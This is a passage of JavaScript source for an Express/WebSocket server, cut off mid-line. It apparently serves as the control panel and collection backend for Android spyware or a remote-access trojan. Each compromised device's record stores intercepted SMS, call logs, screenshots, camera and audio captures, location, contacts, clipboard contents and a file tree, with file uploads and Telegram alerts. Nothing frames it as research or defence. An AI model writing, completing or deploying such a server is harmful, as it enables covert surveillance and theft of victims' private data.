'use strict';
const express = require('express');
const http = require('http');
const path = require('path');
const fs = require('fs');
const os = require('os');
const crypto = require('crypto');
const multer = require('multer');
const WebSocket = require('ws');
const logStore = require('./lib/logStore');
const util = require('./lib/util');
const tg = require('./lib/tg');

const PORT = process.env.PORT || 3000;
const UPLOAD_DIR = process.env.UPLOAD_DIR || path.join(__dirname, 'uploads');
const LOG_PURGE_INTERVAL_MS = 60 * 60 * 1000; // hourly

fs.mkdirSync(UPLOAD_DIR, { recursive: true });

const app = express();
const server = http.createServer(app);
const wss = new WebSocket.Server({ server, path: '/ws' });

// ---------- in-memory store ----------
const devices = new Map();          // uuid -> device object
const socketsByDevice = new Map();  // uuid -> Set<ws>
const wsMeta = new WeakMap();       // ws -> { role, uuid }

// ---------- helpers ----------
function deviceLog(uuid, message, extra = {}) {
    const entry = { ts: Date.now(), message, ...extra };
    logStore.push(uuid, entry);
    const d = devices.get(uuid);
    if (d) {
        d.logs.push(entry);
        if (d.logs.length > 2000) d.logs.splice(0, d.logs.length - 2000);
    }
    broadcast(uuid, { type: 'log', log: message, entry }, 'panel');
}

function broadcast(uuid, payload, roleFilter = null) {
    const set = socketsByDevice.get(uuid);
    if (!set) return;
    const raw = JSON.stringify(payload);
    for (const ws of set) {
        try {
            if (ws.readyState !== WebSocket.OPEN) continue;
            const meta = wsMeta.get(ws);
            if (roleFilter && (!meta || meta.role !== roleFilter)) continue;
            ws.send(raw);
        } catch {}
    }
}

function sendTelegram(text) {
    tg.send(text);
}

function getOrCreateDevice(uuid) {
    if (!devices.has(uuid)) {
        devices.set(uuid, {
            uuid, name: 'unknown', model: '', android: '', ip: '',
            lastSeen: Date.now(), online: false,
            logs: [],
            sms: [], smsList: [], lastSmsText: '',
            calls: [], lastCallText: '',
            screenshots: [], screenshotGallery: [], lastShotText: '',
            lastCameraText: '', screenRecordGallery: [], audioFiles: [],
            latestFile: null, lastFileText: '',
            lat: null, lon: null, latestLocation: null, lastLocationText: '',
            deviceInfoList: [], appsList: [], contacts: [],
            clipboardData: [], fileTree: [],
        });
    }
    return devices.get(uuid);
}

// ---------- multer (collision-resistant, no traversal) ----------
const upload = multer({
    storage: multer.diskStorage({
        destination: (req, file, cb) => cb(null, UPLOAD_DIR),
        filename: (req, file, cb) => {
            const safe = util.safeName(file.originalname || 'file');
            cb(null, `${Date.now()}-${crypto.randomBytes(4).toString('hex')}-${safe}`);
        },
    }),
    limits: { fileSize: 100 * 1024 * 1024 },
});

// ---------- REST ----------
app.use(express.json({ limit: '2mb' }));

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'panel.html'));
});

app.get('/api/devices', (req, res) => {
    const list = [...devices.values()].map(d => ({
        uuid: d.uuid, name: d.name, model: d.model, android: d.android,
        ip: d.ip, online: d.online, lastSeen: d.lastSeen,
    }));
    res.json({ devices: list });
});

app.get('/api/get-logs', (req, res) => {
    const { uuid, limit } = req.query;
    if (!uuid) return res.status(400).json({ error: 'uuid required' });
    res.json({ logs: logStore.get(String(uuid)).slice(-Math.min(Number(limit) || 500, 2000)) });
});

app.post('/api/upload', upload.single('file'), (req, res) => {
    if (!req.file) return res.status(400).json({ error: 'no file' });
    const url = `/uploads/${req.file.filename}`;
    const uuid = req.body.uuid;
    if (uuid && devices.has(uuid)) {
        const d = devices.get(uuid);
        d.latestFile = url;
        d.lastFileText = url;
        deviceLog(uuid, `📄 upload: ${req.file.originalname}`, { file_url: url });
    }
    res.json({ ok: true, url });
});

app.use('/uploads', express.static(UPLOAD_DIR));

app.delete('/api/devices/:uuid', (req, res) => {
    const { uuid } = req.params;
    const d = devi
